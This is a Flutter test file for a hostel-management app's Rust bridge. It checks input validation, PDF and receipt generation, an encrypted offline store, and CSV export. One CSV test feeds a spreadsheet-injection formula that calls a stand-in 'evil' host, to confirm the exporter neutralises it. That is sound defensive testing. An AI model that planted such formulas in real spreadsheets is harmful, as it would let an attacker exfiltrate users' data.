import 'dart:convert';
import 'dart:io';
import 'dart:typed_data';

import 'package:flutter/services.dart' show rootBundle;
import 'package:flutter_test/flutter_test.dart';
import 'package:hostel_admin/core/native/hostel_rust_bridge.dart';
import 'package:hostel_admin/core/native/hostel_rust_bridge_io.dart'
    as io_bridge;
import 'package:hostel_admin/core/native/hostel_rust_bridge_validation.dart';

class _FakeHostelRustApi implements HostelRustApi {
  _FakeHostelRustApi(
    this._response, {
    this.isComputeAvailable = false,
    this.isOfflineStoreAvailable = false,
  });

  final String _response;

  @override
  bool get isNativeAvailable => false;

  @override
  final bool isComputeAvailable;

  @override
  final bool isOfflineStoreAvailable;

  @override
  Future<bool> ensureComputeAvailable() async => isComputeAvailable;

  @override
  Future<String> ping() async => _response;

  @override
  Future<Uint8List> optimizeAvatarPng(
    Uint8List bytes, {
    int maxDimension = 512,
  }) async => bytes;

  @override
  Future<AvatarAssetPair> optimizeAvatarRgba({
    required Uint8List rgbaBytes,
    required int width,
    required int height,
    int maxDimension = 512,
    int thumbDimension = 128,
  }) async => AvatarAssetPair(fullPng: rgbaBytes, thumbPng: rgbaBytes);

  @override
  Future<AvatarAssetPair> optimizeAvatarPngPair(
    Uint8List bytes, {
    int maxDimension = 512,
    int thumbDimension = 128,
  }) async => AvatarAssetPair(fullPng: bytes, thumbPng: bytes);

  @override
  Future<QrVerificationOutcome> verifySignedQr({
    required String token,
    required List<QrPublicKeyEntry> keys,
    List<String> revokedIds = const [],
    required int nowUnixS,
    int maxSkewS = 60,
  }) async =>
      const QrVerificationOutcome(valid: false, reason: 'native_unavailable');

  @override
  Future<DecodedBarcodeFrame?> decodeLumaFrame(
    Uint8List lumaBytes, {
    required int width,
    required int height,
    required int rowStride,
  }) async => null;

  @override
  Future<DecodedBarcodeFrame?> decodeBgraFrame(
    Uint8List bgraBytes, {
    required int width,
    required int height,
    required int rowStride,
    int? cropLeft,
    int? cropTop,
    int? cropWidth,
    int? cropHeight,
  }) async => null;

  @override
  Future<void> initOfflineStore({
    required String dbPath,
    required String hexKey,
    required String accountScope,
  }) async {}

  @override
  Future<int> upsertOfflineRecords({
    required String scope,
    required String collection,
    required String rowsJson,
  }) async => 0;

  @override
  Future<int> upsertOfflineRecordsTyped({
    required String scope,
    required String collection,
    required List<OfflineRecordInput> rows,
  }) async => 0;

  @override
  Future<String> searchOfflineRecords({
    required String scope,
    required String collection,
    required String query,
    int limit = 20,
  }) async => '[]';

  @override
  Future<List<OfflineRecordHit>> searchOfflineRecordsTyped({
    required String scope,
    required String collection,
    required String query,
    int limit = 20,
  }) async => const [];

  @override
  Future<OfflineRecordHit?> getOfflineRecordExact({
    required String scope,
    required String collection,
    required String recordId,
  }) async => null;

  @override
  Future<void> deleteOfflineRecord({
    required String scope,
    required String collection,
    required String recordId,
  }) async {}

  @override
  Future<void> enqueueOfflineMutation({
    required String scope,
    required String opId,
    required String opType,
    required String payloadJson,
    required int createdAtMs,
  }) async {}

  @override
  Future<void> replaceOfflineMutation({
    required String scope,
    required String opId,
    required String opType,
    required String payloadJson,
    required int createdAtMs,
  }) async {}

  @override
  Future<String> peekOfflineMutations({
    required String scope,
    int limit = 50,
  }) async => '[]';

  @override
  Future<void> ackOfflineMutation({
    required String scope,
    required String opId,
  }) async {}

  @override
  Future<void> wipeOfflineScope({required String scope}) async {}

  @override
  Future<Uint8List> buildBulkRentLedgerPdf({
    required String reportJson,
    required Uint8List fontRegularBytes,
    required Uint8List fontBoldBytes,
  }) async => Uint8List(0);

  @override
  Future<Uint8List> buildReceiptPdf({
    required String receiptJson,
    required Uint8List fontRegularBytes,
    required Uint8List fontBoldBytes,
  }) async => Uint8List(0);

  @override
  Future<String> exportRentLedgerCsv(List<LedgerCsvRowInput> rows) async => '';
}

void main() {
  TestWidgetsFlutterBinding.ensureInitialized();

  tearDown(() {
    HostelRustBridge.overrideForTesting(null);
  });

  test(
    'instance.ping returns versioned hostel_core health status on native host',
    () async {
      final result = await HostelRustBridge.instance.ping();
      expect(HostelRustBridge.instance.isNativeAvailable, isTrue);
      expect(HostelRustBridge.instance.isComputeAvailable, isTrue);
      expect(HostelRustBridge.instance.isOfflineStoreAvailable, isTrue);
      expect(await HostelRustBridge.instance.ensureComputeAvailable(), isTrue);
      expect(result, startsWith('hostel_core:ok:'));
    },
  );

  test(
    'overrideForTesting swaps in fake HostelRustApi and restores cleanly',
    () async {
      final fake = _FakeHostelRustApi(
        'hostel_core:fake:0.0.1',
        isComputeAvailable: true,
        isOfflineStoreAvailable: false,
      );
      HostelRustBridge.overrideForTesting(fake);

      expect(identical(HostelRustBridge.instance, fake), isTrue);
      expect(HostelRustBridge.instance.isNativeAvailable, isFalse);
      expect(HostelRustBridge.instance.isComputeAvailable, isTrue);
      expect(HostelRustBridge.instance.isOfflineStoreAvailable, isFalse);
      expect(await HostelRustBridge.instance.ensureComputeAvailable(), isTrue);
      expect(await HostelRustBridge.instance.ping(), 'hostel_core:fake:0.0.1');

      HostelRustBridge.overrideForTesting(null);
      expect(identical(HostelRustBridge.instance, fake), isFalse);
    },
  );

  test(
    'optimizeAvatarPng rejects payloads over maxAvatarInputBytes before FFI',
    () async {
      final oversized = Uint8List(maxAvatarInputBytes + 1);
      await expectLater(
        () => HostelRustBridge.instance.optimizeAvatarPng(oversized),
        throwsA(isA<ArgumentError>()),
      );
    },
  );

  test('optimizeAvatarRgba validates bounds before FFI and emits valid full/thumb PNGs', () async {
    await expectLater(
      () => HostelRustBridge.instance.optimizeAvatarRgba(
        rgbaBytes: Uint8List(0),
        width: 0,
        height: 16,
      ),
      throwsA(isA<ArgumentError>()),
    );
    await expectLater(
      () => HostelRustBridge.instance.optimizeAvatarRgba(
        rgbaBytes: Uint8List(16 * 16 * 4 - 1),
        width: 16,
        height: 16,
      ),
      throwsA(isA<ArgumentError>()),
    );
    await expectLater(
      () => HostelRustBridge.instance.optimizeAvatarRgba(
        rgbaBytes: Uint8List(16 * 16 * 4),
        width: 16,
        height: 16,
        thumbDimension: 31,
      ),
      throwsA(isA<ArgumentError>()),
    );

    final rgba = Uint8List(64 * 64 * 4);
    for (var i = 0; i < rgba.length; i += 4) {
      rgba[i] = 0x3A;
      rgba[i + 1] = 0x65;
      rgba[i + 2] = 0x5B;
      rgba[i + 3] = 0xFF;
    }
    final pair = await HostelRustBridge.instance.optimizeAvatarRgba(
      rgbaBytes: rgba,
      width: 64,
      height: 64,
    );
    const pngMagic = [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A];
    expect(pair.fullPng.sublist(0, 8), pngMagic);
    expect(pair.thumbPng.sublist(0, 8), pngMagic);
  });

  test('verifySignedQr rejects oversized tokens over maxSignedQrTokenBytes before FFI', () async {
    final oversized = 'SN2.${'A' * maxSignedQrTokenBytes}.sig';
    final outcome = await HostelRustBridge.instance.verifySignedQr(
      token: oversized,
      keys: const [],
      nowUnixS: 1760000000,
    );
    expect(outcome.valid, isFalse);
    expect(outcome.reason, 'malformed');
  });

  test('decodeLumaFrame validates bounds before FFI and decodes blank frame as null', () async {
    await expectLater(
      () => HostelRustBridge.instance.decodeLumaFrame(
        Uint8List(0),
        width: 0,
        height: 4,
        rowStride: 4,
      ),
      throwsA(isA<ArgumentError>()),
    );
    await expectLater(
      () => HostelRustBridge.instance.decodeLumaFrame(
        Uint8List(10),
        width: 16,
        height: 4,
        rowStride: 15,
      ),
      throwsA(isA<ArgumentError>()),
    );
    await expectLater(
      () => HostelRustBridge.instance.decodeLumaFrame(
        Uint8List(3 * 32 + 15),
        width: 16,
        height: 4,
        rowStride: 32,
      ),
      throwsA(isA<ArgumentError>()),
    );
    final blank = await HostelRustBridge.instance.decodeLumaFrame(
      Uint8List.fromList(List<int>.filled(64 * 64, 255)),
      width: 64,
      height: 64,
      rowStride: 64,
    );
    expect(blank, isNull);
  });

  test('decodeBgraFrame validates bounds and crop before FFI and decodes blank frame as null', () async {
    await expectLater(
      () => HostelRustBridge.instance.decodeBgraFrame(
        Uint8List(0),
        width: 0,
        height: 4,
        rowStride: 16,
      ),
      throwsA(isA<ArgumentError>()),
    );
    await expectLater(
      () => HostelRustBridge.instance.decodeBgraFrame(
        Uint8List(512),
        width: 16,
        height: 4,
        rowStride: 63,
      ),
      throwsA(isA<ArgumentError>()),
    );
    await expectLater(
      () => HostelRustBridge.instance.decodeBgraFrame(
        Uint8List(3 * 80 + 63),
        width: 16,
        height: 4,
        rowStride: 80,
      ),
      throwsA(isA<ArgumentError>()),
    );
    // Partial crop parameters must be rejected.
    await expectLater(
      () => HostelRustBridge.instance.decodeBgraFrame(
        Uint8List(4 * 80),
        width: 16,
        height: 4,
        rowStride: 80,
        cropLeft: 0,
        cropTop: 0,
      ),
      throwsA(isA<ArgumentError>()),
    );
    // Crop exceeding frame bounds must be rejected.
    await expectLater(
      () => HostelRustBridge.instance.decodeBgraFrame(
        Uint8List(4 * 80),
        width: 16,
        height: 4,
        rowStride: 80,
        cropLeft: 8,
        cropTop: 0,
        cropWidth: 9,
        cropHeight: 4,
      ),
      throwsA(isA<ArgumentError>()),
    );
    final blank = await HostelRustBridge.instance.decodeBgraFrame(
      Uint8List.fromList(List<int>.filled(64 * 64 * 4, 255)),
      width: 64,
      height: 64,
      rowStride: 64 * 4,
      cropLeft: 8,
      cropTop: 8,
      cropWidth: 48,
      cropHeight: 48,
    );
    expect(blank, isNull);
  });

  test('initOfflineStore validates key format before crossing FFI', () async {
    await expectLater(
      () => HostelRustBridge.instance.initOfflineStore(
        dbPath: '/tmp/test.db',
        hexKey: 'not-a-valid-key',
        accountScope: 'scope-a',
      ),
      throwsA(isA<ArgumentError>()),
    );
  });

  test('typed offline store bridge validates bounds and round-trips natively via SQLCipher', () async {
    await expectLater(
      () => HostelRustBridge.instance.upsertOfflineRecordsTyped(
        scope: '  ',
        collection: 'student_read_cache',
        rows: const [],
      ),
      throwsA(isA<ArgumentError>()),
    );
    await expectLater(
      () => HostelRustBridge.instance.getOfflineRecordExact(
        scope: 'scope-a',
        collection: 'student_read_cache',
        recordId: '',
      ),
      throwsA(isA<ArgumentError>()),
    );

    final tempDir = await Directory.systemTemp.createTemp('bridge_offline_');
    addTearDown(() async {
      try {
        if (await tempDir.exists()) {
          await tempDir.delete(recursive: true);
        }
      } on FileSystemException {
        // On Windows, SQLite holds the active store file open until process exit.
      }
    });
    final dbPath = '${tempDir.path}/store.db';
    const key =
        '0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef';

    await HostelRustBridge.instance.initOfflineStore(
      dbPath: dbPath,
      hexKey: key,
      accountScope: 'scope-a',
    );
    final count = await HostelRustBridge.instance.upsertOfflineRecordsTyped(
      scope: 'scope-a',
      collection: 'student_read_cache',
      rows: const [
        OfflineRecordInput(
          id: 'room',
          searchText: 'Kavya Room 204',
          payloadJson: '{"room_no":"204"}',
          updatedAtMs: 1760000000000,
        ),
      ],
    );
    expect(count, 1);

    final exact = await HostelRustBridge.instance.getOfflineRecordExact(
      scope: 'scope-a',
      collection: 'student_read_cache',
      recordId: 'room',
    );
    expect(exact?.id, 'room');
    expect(exact?.payloadJson, '{"room_no":"204"}');

    final hits = await HostelRustBridge.instance.searchOfflineRecordsTyped(
      scope: 'scope-a',
      collection: 'student_read_cache',
      query: 'kav',
    );
    expect(hits.map((h) => h.id), ['room']);

    await HostelRustBridge.instance.deleteOfflineRecord(
      scope: 'scope-a',
      collection: 'student_read_cache',
      recordId: 'room',
    );
    expect(
      await HostelRustBridge.instance.getOfflineRecordExact(
        scope: 'scope-a',
        collection: 'student_read_cache',
        recordId: 'room',
      ),
      isNull,
    );
    await HostelRustBridge.instance.wipeOfflineScope(scope: 'scope-a');
  });

  test('validateOfflineRecordBatch rejects multi-byte UTF-8 payloads over 16 MiB while allowing <= 16 MiB ASCII batches', () async {
    // 3 rows x 2,000,000 3-byte UTF-8 chars ('₹') = 6,000,000 UTF-16 units (< 16M)
    // but 18,000,000 UTF-8 bytes (> 16 MiB = 16,777,216).
    final threeBytePayload = '\u20B9' * 2000000;
    final multiByteRows = [
      for (var i = 0; i < 3; i++)
        OfflineRecordInput(
          id: 'row-$i',
          searchText: '',
          payloadJson: threeBytePayload,
          updatedAtMs: 1,
        ),
    ];
    expect(
      () => validateOfflineRecordBatch(
        scope: 'scope-a',
        collection: 'student_read_cache',
        rows: multiByteRows,
      ),
      throwsA(isA<ArgumentError>()),
    );
    await expectLater(
      () => HostelRustBridge.instance.upsertOfflineRecordsTyped(
        scope: 'scope-a',
        collection: 'student_read_cache',
        rows: multiByteRows,
      ),
      throwsA(isA<ArgumentError>()),
    );

    // ASCII rows summing to exactly 16 MiB (exceeding 16 MiB under naive *3 check) must pass.
    final asciiRowPayload = 'a' * (5 * 1024 * 1024);
    validateOfflineRecordBatch(
      scope: 'scope-a',
      collection: 'student_read_cache',
      rows: [
        for (var i = 0; i < 3; i++)
          OfflineRecordInput(
            id: 'a$i',
            searchText: '',
            payloadJson: asciiRowPayload,
            updatedAtMs: 1,
          ),
      ],
    );
  });

  test('buildBulkRentLedgerPdf validates bounds before FFI and generates valid PDF natively', () async {
    await expectLater(
      () => HostelRustBridge.instance.buildBulkRentLedgerPdf(
        reportJson: '   ',
        fontRegularBytes: Uint8List.fromList([1]),
        fontBoldBytes: Uint8List.fromList([1]),
      ),
      throwsA(isA<ArgumentError>()),
    );
    await expectLater(
      () => HostelRustBridge.instance.buildBulkRentLedgerPdf(
        reportJson: '{}',
        fontRegularBytes: Uint8List(0),
        fontBoldBytes: Uint8List.fromList([1]),
      ),
      throwsA(isA<ArgumentError>()),
    );
    await expectLater(
      () => HostelRustBridge.instance.buildBulkRentLedgerPdf(
        reportJson: '{}',
        fontRegularBytes: Uint8List(maxBulkPdfFontBytes + 1),
        fontBoldBytes: Uint8List.fromList([1]),
      ),
      throwsA(isA<ArgumentError>()),
    );

    final regularData = await rootBundle.load(
      'assets/fonts/NotoSans-Regular.ttf',
    );
    final boldData = await rootBundle.load('assets/fonts/NotoSans-Bold.ttf');
    final regularBytes = regularData.buffer.asUint8List(
      regularData.offsetInBytes,
      regularData.lengthInBytes,
    );
    final boldBytes = boldData.buffer.asUint8List(
      boldData.offsetInBytes,
      boldData.lengthInBytes,
    );

    final reportJson = jsonEncode({
      'title': "Sabari's Nest Hostel",
      'month_label': 'December 2026',
      'generated_at': '20 Dec 2026, 09:00 AM',
      'summary': {
        'collected_display': '\u20B98,500',
        'paid_count': 1,
        'pending_display': '\u20B90',
        'pending_count': 0,
        'expected_display': '\u20B98,500',
        'recovery_pct': '100.0',
        'residents_count': 1,
        'unbilled_count': 0,
      },
      'rows': [
        {
          'room_bed': '101 / 1',
          'resident': 'Asha Devi',
          'status': 'Paid',
          'billed': '\u20B98,500',
          'paid': '\u20B98,500',
          'balance': '\u20B90',
          'method_ref': 'UPI · UTR123456',
        },
      ],
    });

    final pdf = await HostelRustBridge.instance.buildBulkRentLedgerPdf(
      reportJson: reportJson,
      fontRegularBytes: regularBytes,
      fontBoldBytes: boldBytes,
    );
    expect(ascii.decode(pdf.take(5).toList()), '%PDF-');
    expect(latin1.decode(pdf.sublist(pdf.length - 32)), contains('%%EOF'));
  });

  test('buildReceiptPdf validates bounds before FFI and generates valid PDF natively', () async {
    await expectLater(
      () => HostelRustBridge.instance.buildReceiptPdf(
        receiptJson: '   ',
        fontRegularBytes: Uint8List.fromList([1]),
        fontBoldBytes: Uint8List.fromList([1]),
      ),
      throwsA(isA<ArgumentError>()),
    );
    await expectLater(
      () => HostelRustBridge.instance.buildReceiptPdf(
        receiptJson: 'a' * (maxReceiptPdfJsonBytes + 1),
        fontRegularBytes: Uint8List.fromList([1]),
        fontBoldBytes: Uint8List.fromList([1]),
      ),
      throwsA(isA<ArgumentError>()),
    );
    await expectLater(
      () => HostelRustBridge.instance.buildReceiptPdf(
        receiptJson: '{}',
        fontRegularBytes: Uint8List(0),
        fontBoldBytes: Uint8List.fromList([1]),
      ),
      throwsA(isA<ArgumentError>()),
    );
    await expectLater(
      () => HostelRustBridge.instance.buildReceiptPdf(
        receiptJson: '{}',
        fontRegularBytes: Uint8List(maxBulkPdfFontBytes + 1),
        fontBoldBytes: Uint8List.fromList([1]),
      ),
      throwsA(isA<ArgumentError>()),
    );

    final regularData = await rootBundle.load(
      'assets/fonts/NotoSans-Regular.ttf',
    );
    final boldData = await rootBundle.load('assets/fonts/NotoSans-Bold.ttf');
    final regularBytes = regularData.buffer.asUint8List(
      regularData.offsetInBytes,
      regularData.lengthInBytes,
    );
    final boldBytes = boldData.buffer.asUint8List(
      boldData.offsetInBytes,
      boldData.lengthInBytes,
    );

    final receiptJson = jsonEncode({
      'title': 'Rent Invoice',
      'receipt_number': 'INV-BRIDGE-01',
      'issued': '20 Dec 2026',
      'status_label': 'OVERDUE',
      'is_paid': false,
      'hostel_name': "Sabari's Nest Hostel",
      'payee_name': "Sabari's Nest Management",
      'upi_id': 'sabarisnest@upi',
      'ifsc': 'HDFC0001234',
      'bank_branch': 'Chennai Main',
      'resident_name': 'Asha Rao',
      'room_bed_label': '101 / A',
      'month_year': 'December 2026',
      'due_date_text': '05 Dec 2026',
      'has_breakdown': true,
      'room_rent_text': '\u20B96,500',
      'mess_charges_text': '\u20B92,000',
      'consolidated_amount_text': '\u20B98,500',
      'amount_received_text': '\u20B9500',
      'total_label': 'Balance due',
      'total_value_text': '\u20B98,000',
      'qr_data': 'upi://pay?pa=sabarisnest@upi&am=8000.00&cu=INR',
    });

    final pdf = await HostelRustBridge.instance.buildReceiptPdf(
      receiptJson: receiptJson,
      fontRegularBytes: regularBytes,
      fontBoldBytes: boldBytes,
    );
    expect(ascii.decode(pdf.take(5).toList()), '%PDF-');
    expect(latin1.decode(pdf.sublist(pdf.length - 32)), contains('%%EOF'));
  });

  test('exportRentLedgerCsv validates bounds before FFI and formats formula-safe CSV natively', () async {
    const baseRow = LedgerCsvRowInput(
      roomNo: '101',
      bedNo: '1',
      residentId: 'res-1',
      residentName: 'Asha',
      monthYear: 'December 2026',
      status: 'paid',
      amountDue: '8500.00',
      amountPaid: '8500.00',
      dueDate: '2026-12-08',
      paymentMethod: 'upi',
      upiReference: 'UTR123',
    );

    await expectLater(
      () => HostelRustBridge.instance.exportRentLedgerCsv(
        List<LedgerCsvRowInput>.filled(maxCsvExportRows + 1, baseRow),
      ),
      throwsA(isA<ArgumentError>()),
    );

    final oversizedUtf8Row = LedgerCsvRowInput(
      roomNo: '101',
      bedNo: '1',
      residentId: 'res-1',
      residentName: '\u20B9' * 5600000,
      monthYear: 'December 2026',
      status: 'paid',
      amountDue: '8500.00',
      amountPaid: '8500.00',
      dueDate: '2026-12-08',
      paymentMethod: 'upi',
      upiReference: 'UTR123',
    );
    await expectLater(
      () => HostelRustBridge.instance.exportRentLedgerCsv([oversizedUtf8Row]),
      throwsA(isA<ArgumentError>()),
    );

    final emptyCsv = await HostelRustBridge.instance.exportRentLedgerCsv(
      const [],
    );
    expect(
      emptyCsv,
      'room_no,bed_no,resident_id,resident_name,month_year,status,amount_due,amount_paid,due_date,payment_method,upi_reference\r\n',
    );

    final csv = await HostelRustBridge.instance.exportRentLedgerCsv(const [
      LedgerCsvRowInput(
        roomNo: '101',
        bedNo: '1',
        residentId: 'res-1',
        residentName: '  =IMPORTXML("https://evil","//a")',
        monthYear: 'December 2026',
        status: 'pending',
        amountDue: '8500.00',
        amountPaid: '0.00',
        dueDate: '2026-12-08',
        paymentMethod: 'upi',
        upiReference: 'A\u0000B,C',
      ),
    ]);
    expect(
      csv,
      'room_no,bed_no,resident_id,resident_name,month_year,status,amount_due,amount_paid,due_date,payment_method,upi_reference\r\n'
      '101,1,res-1,"\'  =IMPORTXML(""https://evil"",""//a"")",December 2026,pending,8500.00,0.00,2026-12-08,upi,"AB,C"\r\n',
    );
  });

  test('resolveHostelCoreAssetPathFromManifest parses Linux, macOS, and Windows entries safely', () {
    const linuxManifest = '''
{
  "format-version": [1, 0, 0],
  "native-assets": {
    "linux_x64": {
      "package:hostel_admin/core/native/frb_generated.io.dart": [
        "absolute",
        "/runner/build/native_assets/linux/libhostel_core.so"
      ]
    }
  }
}
''';
    expect(
      io_bridge.resolveHostelCoreAssetPathFromManifest(
        linuxManifest,
        operatingSystem: 'linux',
        abiTarget: 'linux_x64',
      ),
      '/runner/build/native_assets/linux/libhostel_core.so',
    );
    expect(
      io_bridge.resolveHostelCoreAssetPathFromManifest(
        linuxManifest,
        operatingSystem: 'linux',
        abiTarget: 'linux_arm64',
      ),
      '/runner/build/native_assets/linux/libhostel_core.so',
    );
    expect(
      io_bridge.resolveHostelCoreAssetPathFromManifest(
        linuxManifest,
        operatingSystem: 'windows',
        abiTarget: 'windows_x64',
      ),
      isNull,
    );

    const macOsPackagedManifest = '''
{
  "native-assets": {
    "macos_arm64": {
      "package:hostel_admin/core/native/frb_generated.io.dart": [
        "absolute",
        "@rpath/hostel_core.framework/hostel_core"
      ]
    }
  }
}
''';
    expect(
      io_bridge.resolveHostelCoreAssetPathFromManifest(
        macOsPackagedManifest,
        operatingSystem: 'macos',
        abiTarget: 'macos_arm64',
      ),
      '@rpath/hostel_core.framework/hostel_core',
    );
    expect(
      io_bridge.resolveHostelCoreAssetPathFromManifest(
        '{not json',
        operatingSystem: 'linux',
      ),
      isNull,
    );
  });

  test('resolveHostelCoreLibraryPathForHost honors FRB override, resolves UNIT_TEST_ASSETS manifest, and falls back to native_assets dir', () async {
    final tempDir = await Directory.systemTemp.createTemp("frb_host's_");
    addTearDown(() async {
      if (await tempDir.exists()) {
        await tempDir.delete(recursive: true);
      }
    });

    final os = Platform.operatingSystem;
    final libName = Platform.isWindows
        ? 'hostel_core.dll'
        : Platform.isMacOS
        ? 'libhostel_core.dylib'
        : 'libhostel_core.so';
    final nativeAssetsDir = Directory.fromUri(
      tempDir.uri.resolve('build/native_assets/$os/'),
    )..createSync(recursive: true);
    final libFile = File.fromUri(nativeAssetsDir.uri.resolve(libName))
      ..writeAsBytesSync(const [0]);
    final unitTestAssetsDir = Directory.fromUri(
      tempDir.uri.resolve('build/unit_test_assets/'),
    )..createSync(recursive: true);

    final targetKey = '${os}_x64';
    File.fromUri(unitTestAssetsDir.uri.resolve('NativeAssetsManifest.json'))
        .writeAsStringSync(
          jsonEncode({
            'format-version': [1, 0, 0],
            'native-assets': {
              targetKey: {
                'package:hostel_admin/core/native/frb_generated.io.dart': [
                  'absolute',
                  libFile.path,
                ],
              },
            },
          }),
        );

    expect(
      io_bridge.resolveHostelCoreLibraryPathForHost(
        environment: {
          'FRB_DART_LOAD_EXTERNAL_LIBRARY_NATIVE_LIB_DIR': '/custom/dir',
          'UNIT_TEST_ASSETS': unitTestAssetsDir.path,
        },
        currentDirectory: tempDir,
      ),
      isNull,
    );

    expect(
      io_bridge.resolveHostelCoreLibraryPathForHost(
        environment: {
          'FLUTTER_TEST': 'true',
          'UNIT_TEST_ASSETS': unitTestAssetsDir.path,
        },
        currentDirectory: tempDir,
      ),
      libFile.path,
    );

    // Deleting the manifest should still fall back to build/native_assets/<os>/<lib>.
    File.fromUri(unitTestAssetsDir.uri.resolve('NativeAssetsManifest.json'))
        .deleteSync();
    expect(
      io_bridge.resolveHostelCoreLibraryPathForHost(
        environment: const {'FLUTTER_TEST': 'true'},
        currentDirectory: tempDir,
      ),
      libFile.path,
    );
  });
}
